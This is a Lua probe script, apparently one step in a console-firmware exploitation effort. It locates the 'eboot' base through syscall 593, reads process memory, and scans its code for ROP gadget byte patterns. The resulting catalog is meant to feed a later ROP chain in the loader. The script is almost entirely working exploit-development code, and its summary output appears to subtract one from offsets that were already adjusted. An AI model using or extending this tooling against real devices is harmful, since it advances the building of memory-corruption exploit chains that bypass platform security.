-- CRASH_CLASS: LOW
-- PROBE p898: LIVE gadget derivation for the 14.23 loader (p897 v2 prequel)
--
-- prior art:
--   1199h (14.10 era): gadget catalog with byte patterns and offsets +0x992 etc.
--     — the CATALOG shape is valid but the OFFSETS died in p897 v2 (loader kernel
--     crash mid-chain right after eboot print). The 14.23 loader's eboot is
--     segmented/baseshifted from 14.10; no reason gadget windows are at the
--     same RVA.
--   p897 VOID: two attempts, attempt-2 killed the loader right after eboot
--     print before any mmap — consistent with ROP running into a phase that
--     derefs a stub from the OLD catalog onto a rebased 14.23 eboot.
--
-- THIS probe derives the LIVE catalog on 14.23, but crash-free: NO chain is
-- built, NO thr spawn, only memory reads + syscalls 593/20. If the byte scan
-- of p897-prereq shapes works, we bank the fresh gadget map with confidence
-- and p897 v2 runs the actual per-set eviction experiment in separate steps.
--
-- Output: the first 3 offsets of each gadget family:
--   pop rax;ret          58 C3
--   pop rdi;ret          5F C3
--   pop rsi;ret          5E C3
--   pop rdx;ret          5A C3
--   bare ret             C3
--   mov [rdi],rax;ret    48 89 07 C3
--   mov rax,[rax];ret    48 8B 00 C3
--   mov eax,[rax];ret    8B 00 C3
--   mov rax,[rsi];ret    48 8B 06 C3
--   xor rax,rax;ret      48 31 C0 C3
--   shl rax,cl;ret       48 D3 E0 C3

print("=== PROBE p898: LIVE gadget derivation (14.23 loader) ===")
print("")

local function N(v)
    if v == nil then return nil end
    if type(v) == "table" then
        local h, l = v.h, v.l
        if h and h >= 0x80000000 then h = h - 0x100000000 end
        return h * 4294967296 + (l or 0)
    end
    if type(v) == "number" then
        if v >= 0x8000000000000000 then v = v - 0x10000000000000000 end
        return v
    end
    return tonumber(v) or 0
end
local function mk(n)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    setmetatable(t, getmetatable(syscall.pipe))
    t.syscall_no = n
    return t
end
local function rd(a)
    local ok, v = pcall(function() return memory.read_dword(uint64(a)) end)
    if ok then return N(v) end return nil
end
local function wd(a, v) pcall(function() memory.write_dword(uint64(a), uint64(v)) end) end

local stub = syscall.pipe.fn_addr
local pid = N(native.fcall_with_rax(stub, 20))
print("pid=" .. pid)
local function alive() return N(native.fcall_with_rax(stub, 20)) == pid end

print("[1] dynlib_get_info for eboot base live")
local ib = memory.alloc(0x200)
wd(N(ib), 0x160)
local ok = pcall(function() mk(593)(uint64(0), ib) end)
local text_lo = rd(N(ib) + 0x108) or 0
local text_hi = rd(N(ib) + 0x10C) or 0
if text_lo < 0 then text_lo = text_lo + 0x100000000 end
if text_hi < 0 then text_hi = text_hi + 0x100000000 end
print("     base = 0x" .. string.format("%08X%08X", text_hi, text_lo))

local base = uint64(string.format("0x%X%08X", text_hi, text_lo))

print("[2] readable check on +0 and +0x1000 and +0x10000 (memory reads)")
for _, o in ipairs({0, 0x1000, 0x10000, 0x100000, 0x200000, 0x400000, 0x800000}) do
    local v = rd(base + uint64(o))
    print(string.format("     +0x%07X = %s (%s)", o,
      tostring(v), type(v) == "number" and "readable" or "NOT readable"))
end

if not alive() then print("DEAD after reads — bank and quit"); print("=== DEAD ===") return end

-- ===== byte pattern scan across 2MB text =====
print("")
print("[3] scanning 2MB for gadget byte patterns")
local SCAN_SIZE = 2 * 1024 * 1024
local MAX_PER = 3
local gadgets = {}
local function add(name, off)
    if not gadgets[name] then gadgets[name] = {} end
    if #gadgets[name] < MAX_PER then
        table.insert(gadgets[name], off)
        print(string.format("   FOUND %s at +0x%X", name, off))
    end
end

-- scan using 2-dword reads per 8-byte window (fast)
local progress = 0
for off = 0, SCAN_SIZE - 8, 4 do
    local dw1 = rd(base + uint64(off))
    local dw2 = rd(base + uint64(off) + uint64(4))
    if dw1 and dw2 then
        local b = {}
        b[1] = dw1 % 256; b[2] = math.floor(dw1 / 256) % 256
        b[3] = math.floor(dw1 / 65536) % 256; b[4] = math.floor(dw1 / 16777216) % 256
        b[5] = dw2 % 256; b[6] = math.floor(dw2 / 256) % 256
        b[7] = math.floor(dw2 / 65536) % 256; b[8] = math.floor(dw2 / 16777216) % 256

        for i = 1, 5 do
            -- pop rax;ret = 58 C3
            if b[i] == 0x58 and b[i+1] == 0xC3 then add("pop rax;ret", off + i - 1) end
            -- pop rdi;ret = 5F C3
            if b[i] == 0x5F and b[i+1] == 0xC3 then add("pop rdi;ret", off + i - 1) end
            -- pop rsi;ret = 5E C3
            if b[i] == 0x5E and b[i+1] == 0xC3 then add("pop rsi;ret", off + i - 1) end
            -- pop rdx;ret = 5A C3
            if b[i] == 0x5A and b[i+1] == 0xC3 then add("pop rdx;ret", off + i - 1) end
            -- bare ret
            if b[i] == 0xC3 then add("ret", off + i - 1) end
            -- mov [rdi],rax; ret = 48 89 07 C3
            if b[i] == 0x48 and b[i+1] == 0x89 and b[i+2] == 0x07 and b[i+3] == 0xC3 then
                add("mov [rdi],rax;ret", off + i - 1)
            end
            -- mov rax,[rax];ret = 48 8B 00 C3
            if b[i] == 0x48 and b[i+1] == 0x8B and b[i+2] == 0x00 and b[i+3] == 0xC3 then
                add("mov rax,[rax];ret", off + i - 1)
            end
            -- mov eax,[rax];ret = 8B 00 C3
            if b[i] == 0x8B and b[i+1] == 0x00 and b[i+2] == 0xC3 then
                add("mov eax,[rax];ret", off + i - 1)
            end
            -- mov rax,[rsi];ret = 48 8B 06 C3
            if b[i] == 0x48 and b[i+1] == 0x8B and b[i+2] == 0x06 and b[i+3] == 0xC3 then
                add("mov rax,[rsi];ret", off + i - 1)
            end
            -- xor rax,rax;ret = 48 31 C0 C3
            if b[i] == 0x48 and b[i+1] == 0x31 and b[i+2] == 0xC0 and b[i+3] == 0xC3 then
                add("xor rax,rax;ret", off + i - 1)
            end
            -- shl rax,cl;ret = 48 D3 E0 C3
            if b[i] == 0x48 and b[i+1] == 0xD3 and b[i+2] == 0xE0 and b[i+3] == 0xC3 then
                add("shl rax,cl;ret", off + i - 1)
            end
        end
    end
    if off >= progress + 0x20000 then
        progress = off
        print(string.format("   ... %dKB / %dKB", off / 1024, SCAN_SIZE / 1024))
        if not alive() then print("DEAD mid-scan"); print("=== DEAD ===") return end
    end
end

-- ===== summary =====
print("")
print("--- LIVE gadget catalog (14.23 loader @ 'eboot') ---")
for name, offs in pairs(gadgets) do
    local s = name .. ": "
    for i, o in ipairs(offs) do s = s .. string.format("+0x%X, ", o - 1) end
    print("  " .. s)
end

print("")
print(string.format("[E] loaded alive=%s pid=%u", tostring(alive()), tostring(N(mk(20)())) or tostring(pid)))
print("=== p898 COMPLETE — catalog ready for p897 v2 ===")
